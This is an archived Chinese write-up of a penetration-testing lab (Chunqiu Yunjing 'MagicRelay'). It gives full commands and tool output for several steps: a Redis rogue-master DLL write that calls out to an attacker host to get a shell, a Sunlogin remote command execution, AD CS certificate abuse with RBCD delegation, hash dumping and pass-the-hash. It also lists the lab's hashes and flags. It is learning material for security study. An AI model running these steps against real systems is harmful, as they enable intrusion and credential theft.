---
title: 春秋云镜-MagicRelay
author: fffffilm
blog_name: fffffilm's learning
blog_url: http://fffffilm.top/
source_url: http://fffffilm.top/2025/03/09/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-MagicRelay
published_at: '2025-03-09'
archived_at: '2027-01-02'
category: 10-ctf-writeups
tags: []
summary: enjoy learning
license: 版权归原作者所有
content_hash: sha256:c1c3283488cbc10a0e81ddac156e1d9efe8f40bc945dabf92a312218ce416dd3
---

> **原文标题**：春秋云镜-MagicRelay
> **作者 / 博客**：fffffilm（[fffffilm's learning](http://fffffilm.top/)）
> **原文链接**：<http://fffffilm.top/2025/03/09/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-MagicRelay>
> **发布日期**：2025-03-09 ｜ **归档日期**：2027-01-02
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

渗透

## flag01

fscan 开梭

```cmd
fscan -h 39.98.127.172

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
39.98.127.172:135 open
39.98.127.172:139 open
39.98.127.172:6379 open
[*] alive ports len is: 3
start vulscan
[*] NetInfo
[*]39.98.127.172
   [->]WIN-YUYAOX9Q
   [->]172.22.12.25
[+] Redis 39.98.127.172:6379 unauthorized file:C:\Program Files\Redis/dump.rdb
```

发现有一个redis服务，但是这是个windows靶机，利用条件太苛刻了。参考这篇文章[踩坑记录-Redis(Windows)的getshell](https://xz.aliyun.com/news/7535)

![image-20250309112240398](./images/01.webp)

通过里面说到的工具进行无损写文件。[r35tart/RedisWriteFile: 通过 Redis 主从写出无损文件](https://github.com/r35tart/RedisWriteFile)

那么现在问题就来了，我们该写什么文件呢？没有web服务，且系统版本不对无法利用mof，启动项也不现实。就只能劫持dll了。

参考这篇文章：[文章 - Windows Redis DLL劫持在实战中的利用 - 先知社区](https://xz.aliyun.com/news/13892)

先用[P4r4d1se/dll_hijack](https://github.com/P4r4d1se/dll_hijack)这个项目生成一个dbgmain.dll

vs打开把里面的shellcode改成我们自己的，然后然后选择 `Release` `x64` 生成DLL文件

![image-20250309112005460](./images/02.webp)

```bash
root@dkhkY7buMr7kYt:~/tools/RedisWriteFile# python3 RedisWriteFile.py --rhost 39.98.127.172 --rport 6379 --lhost 156.238.233.55  --lport 8888 --rpath 'C:\\Program Files\\Redis\\' --rfile 'dbghelp.dll' --lfile 'dbghelp.dll'

______         _ _     _    _      _ _      ______ _ _
| ___ \       | (_)   | |  | |    (_) |     |  ___(_) |
| |_/ /___  __| |_ ___| |  | |_ __ _| |_ ___| |_   _| | ___
|    // _ \/ _` | / __| |/\| | '__| | __/ _ \  _| | | |/ _ \
| |\ \  __/ (_| | \__ \  /\  / |  | | ||  __/ |   | | |  __/
\_| \_\___|\__,_|_|___/\/  \/|_|  |_|\__\___\_|   |_|_|\___|

                    Author : R3start
          Reference : redis-rogue-server.py

[info] TARGET 39.98.127.172:6379
[info] SERVER 156.238.233.55:8888
[info] 连接恶意主服务器: 156.238.233.55:8888
[info] 连接恶意主状态: +OK

[info] 设置写出路径为: C:\\Program Files\\Redis\\
[info] 设置写出路径状态: +OK

[info] 设置写出文件为: dbghelp.dll
[info] 设置写出文件状态: +OK

[info] 断开主从连接: +OK

[info] 恢复原始文件名: +OK

root@dkhkY7buMr7kYt:~/tools/RedisWriteFile# redis-cli -h 39.98.127.172
39.98.127.172:6379> bgsave
Background saving started
```

成功上线VSHELL，当然，这里也可以上线CS或者msf。看自己习惯用哪个

![image-20250309171907871](./images/03.webp)

![image-20250309115201288](./images/04.webp)

flag01: flag{58455a83-7516-4a8f-92bf-ca94e7aa33a0}

## flag02

扫一下内网

```cmd
fscan -h 172.22.12.25/24

   ___                              _
  / _ \     ___  ___ _ __ __ _  ___| | __
 / /_\/____/ __|/ __| '__/ _` |/ __| |/ /
/ /_\\_____\__ \ (__| | | (_| | (__|   <
\____/     |___/\___|_|  \__,_|\___|_|\_\
                     fscan version: 1.8.3
start infoscan
(icmp) Target 172.22.12.6     is alive
(icmp) Target 172.22.12.12    is alive
(icmp) Target 172.22.12.25    is alive
(icmp) Target 172.22.12.31    is alive
[*] Icmp alive hosts len is: 4
172.22.12.6:88 open
172.22.12.25:6379 open
172.22.12.31:445 open
172.22.12.25:445 open
172.22.12.12:445 open
172.22.12.6:445 open
172.22.12.31:139 open
172.22.12.12:80 open
172.22.12.12:139 open
172.22.12.12:135 open
172.22.12.6:139 open
172.22.12.25:139 open
172.22.12.31:135 open
172.22.12.6:135 open
172.22.12.25:135 open
172.22.12.31:80 open
172.22.12.31:21 open
[*] alive ports len is: 17
start vulscan
[*] NetInfo
[*]172.22.12.25
   [->]WIN-YUYAOX9Q
   [->]172.22.12.25
[*] NetInfo
[*]172.22.12.31
   [->]WIN-IISQE3PC
   [->]172.22.12.31
[*] NetInfo
[*]172.22.12.12
   [->]WIN-AUTHORITY
   [->]172.22.12.12
[*] NetInfo
[*]172.22.12.6
   [->]WIN-SERVER
   [->]172.22.12.6
[*] NetBios 172.22.12.6     [+] DC:WIN-SERVER.xiaorang.lab       Windows Server 2016 Standard 14393
[*] NetBios 172.22.12.12    WIN-AUTHORITY.xiaorang.lab          Windows Server 2016 Datacenter 14393
[*] NetBios 172.22.12.31    WORKGROUP\WIN-IISQE3PC
[*] OsInfo 172.22.12.6  (Windows Server 2016 Standard 14393)
[+] ftp 172.22.12.31:21:anonymous
   [->]SunloginClient_11.0.0.33826_x64.exe
[*] WebTitle http://172.22.12.12       code:200 len:703    title:IIS Windows Server
[*] WebTitle http://172.22.12.31       code:200 len:703    title:IIS Windows Server
[+] PocScan http://172.22.12.12 poc-yaml-active-directory-certsrv-detect
[+] Redis 172.22.12.25:6379 unauthorized file:C:\Program Files\Redis/dump.rdb
```

看看内网里有什么

> 172.22.12.6 DC:WIN-SERVER.xiaorang.lab
>
> 172.22.12.12 WIN-AUTHORITY.xiaorang.lab
>
> 172.22.12.25 外网
>
> 172.22.12.31 WORKGROUP\WIN-IISQE3PC

发现31主机存在ftp匿名访问，并且里面有一个低版本的向日葵安装包。搜索发现正好存在一个rce漏洞[Mr-xn/sunlogin_rce: 向日葵 RCE](https://github.com/Mr-xn/sunlogin_rce)

先扫一下具体端口

```bash
xrkRce.exe -h 172.22.12.31  -t scan
```

![image-20250309175329789](./images/05.webp)

直接读flag了

```
xrkRce -h 172.22.12.31  -t rce -p 49686 -c "whoami"
xrkRce -h 172.22.12.31  -t rce -p 49686 -c "type "C:\Users\Administrator\flag\flag02.txt""
```

![image-20250309181620846](./images/06.webp)

flag02: flag{29a46b72-8a82-182a-45f3-532475ec6fd4}

## flag04

发现存在SeImpersonatePrivilege特权，使用烂土豆提权拿到system权限，然后做域信息收集

![image-20250309174514000](./images/07.webp)

这里管理员访问不到域

![image-20250309180333895](./images/08.webp)

利用烂土豆提权到system，上线VSHELL

![image-20250309180416006](./images/09.webp)

现在就可以访问到了

![image-20250309181135501](./images/10.webp)

但是用bloodhound没看出什么东西来。回归之前的fscan扫描：

PocScan [http://172.22.12.12](http://172.22.12.12/) poc-yaml-active-directory-certsrv-detect。[CVE-2022-26923 （Certifried） 解释](https://www.hackthebox.com/blog/cve-2022-26923-certifried-explained)

fscan扫描的时候发现CA服务器存在Active Directory 域权限提升漏洞，通过滥用 Active Directory 证书服务 （AD CS） 来请求具有任意攻击者控制的 DNS 主机名的计算机证书，这可以使域中的任何计算机帐户模拟域控制器，从而实现完全的域接管。

先拿到CA名字

![image-20250309182507227](./images/11.webp)

抓一个哈希出来

```
* Username : WIN-YUYAOX9Q$
* Domain   : XIAORANG
* NTLM     : e611213c6a712f9b18a8d056005a4f0f
* SHA1     : 1a8d2c95320592037c0fa583c1f62212d4ff8ce9
```

配置一下hosts

```bash
172.22.12.6 WIN-SERVER.xiaorang.lab
172.22.12.12 xiaorang-WIN-AUTHORITY-CA
172.22.12.6 xiaorang.lab
172.22.12.12 WIN-AUTHORITY.xiaorang.lab
```

利用这个哈希注册一个机器账号来充当域管

```bash
proxychains -q certipy-ad account create -u WIN-YUYAOX9Q$ -hashes e611213c6a712f9b18a8d056005a4f0f  -dc-ip 172.22.12.6 -user citrus -dns WIN-SERVER.xiaorang.lab -debug
```

![image-20250309183029421](./images/12.webp)

得到citrus$\DMlUxkWbuyfEQ3Rq

```bash
proxychains -q certipy-ad find -u '[email protected]' -password 'DMlUxkWbuyfEQ3Rq' -dc-ip 172.22.12.6 -vulnerable -stdout
```

然后申请Machine证书（这里可能会超时，得执行两次

```bash
proxychains -q certipy-ad req -u '[email protected]' -p 'DMlUxkWbuyfEQ3Rq' -ca 'xiaorang-WIN-AUTHORITY-CA' -target 172.22.12.12 -dc-ip 172.22.12.6 -template 'Machine' -debug
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[+] Generating RSA key
[*] Requesting certificate via RPC
[+] Trying to connect to endpoint: ncacn_np:172.22.12.12[\pipe\cert]
[+] Connected to endpoint: ncacn_np:172.22.12.12[\pipe\cert]
[*] Successfully requested certificate
[*] Request ID is 4
[*] Got certificate with DNS Host Name 'WIN-SERVER.xiaorang.lab'
[*] Certificate object SID is 'S-1-5-21-3745972894-1678056601-2622918667-1106'
[*] Saved certificate and private key to 'win-server.pfx'
```

然后拿域管哈希

```bash
proxychains -q certipy-ad auth -pfx win-server.pfx -dc-ip 172.22.12.6
```

报错了

![image-20250309184102848](./images/13.webp)

是因为获取的证书没有EKU[Pass the Certificate | The Hacker Recipes](https://www.thehacker.recipes/ad/movement/schannel/passthecert)

```bash
certipy-ad cert -pfx win-server.pfx -nokey -out win-server.crt
certipy-ad cert -pfx win-server.pfx -nocert -out win-server.key
```

通过[passthecert.py](https://github.com/lefayjey/PentestTools/blob/master/windows/passthecert.py)将证书配置到域控的RBCD

```bash
proxychains -q python3 passthecert.py -action write_rbcd -crt win-server.crt -key win-server.key -domain xiaorang.lab -dc-ip 172.22.12.6 -delegate-to 'win-server$' -delegate-from 'citrus$'

[*] Attribute msDS-AllowedToActOnBehalfOfOtherIdentity is empty
[*] Delegation rights modified successfully!
[*] citrus$ can now impersonate users on win-server$ via S4U2Proxy
[*] Accounts allowed to act on behalf of other identity:
[*]     citrus$      (S-1-5-21-3745972894-1678056601-2622918667-1106)
```

申请一张cifs服务的ST

```bash
proxychains -q impacket-getST xiaorang.lab/'citrus$':'DMlUxkWbuyfEQ3Rq' -spn cifs/win-server.xiaorang.lab -impersonate Administrator -dc-ip 172.22.12.6
```

![image-20250309190228011](./images/14.webp)

导入票据

```bash
export KRB5CCNAME=Administrator@[email protected]
```

打PTT

```bash
proxychains -q python3 psexec.py xiaorang.lab/[email protected] -k -no-pass -target-ip 172.22.12.6 -codec gbk
```

![image-20250309191033211](./images/15.webp)

flag04: flag{4c7d6e81-3161-4853-b93f-349ab74a60e5}

## flag03

利用ptt转储哈希

```python
proxychains -q python3 secretsdump.py 'xiaorang.lab/[email protected]' -target-ip 172.22.12.6 -no-pass -k
```

![image-20250309194158116](./images/16.webp)

有两个管理员，看看哪个是对的

```bash
┌──(root㉿kali)-[~/Desktop/tools/impacket/examples]
└─# proxychains -q crackmapexec smb   172.22.12.12 -u 'administrator' -H 'd418e6aaeff1177bee5f84cf0466802c'
SMB         172.22.12.12    445    WIN-AUTHORITY    [*] Windows Server 2016 Datacenter 14393 x64 (name:WIN-AUTHORITY) (domain:xiaorang.lab) (signing:False) (SMBv1:True)
SMB         172.22.12.12    445    WIN-AUTHORITY    [-] xiaorang.lab\administrator:d418e6aaeff1177bee5f84cf0466802c STATUS_LOGON_FAILURE

┌──(root㉿kali)-[~/Desktop/tools/impacket/examples]
└─# proxychains -q crackmapexec smb   172.22.12.12 -u 'administrator' -H 'aa95e708a5182931157a526acf769b13'
SMB         172.22.12.12    445    WIN-AUTHORITY    [*] Windows Server 2016 Datacenter 14393 x64 (name:WIN-AUTHORITY) (domain:xiaorang.lab) (signing:False) (SMBv1:True)
SMB         172.22.12.12    445    WIN-AUTHORITY    [+] xiaorang.lab\administrator:aa95e708a5182931157a526acf769b13 (Pwn3d!)
```

打PTH拿最后的flag

```bash
proxychains -q python3 wmiexec.py -hashes :aa95e708a5182931157a526acf769b13 xiaorang.lab/[email protected] -codec gbk
```

![image-20250309195018724](./images/17.webp)

flag03: flag{317621a6-bb66-4154-b157-365c871d52d2}

参考文章

> [MagicRelay - C1trus](https://c1trus.top/24-%E6%B8%97%E9%80%8F/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C/%E4%BB%BF%E7%9C%9F%E5%9C%BA%E6%99%AF/magicrelay.html)
>
> [内网渗透—春秋云镜篇之2022网鼎杯-腾讯云开发者社区-腾讯云](https://cloud.tencent.com/developer/article/2391445)
>
> [文章 - Windows Redis DLL劫持在实战中的利用 - 先知社区](https://xz.aliyun.com/news/13892)
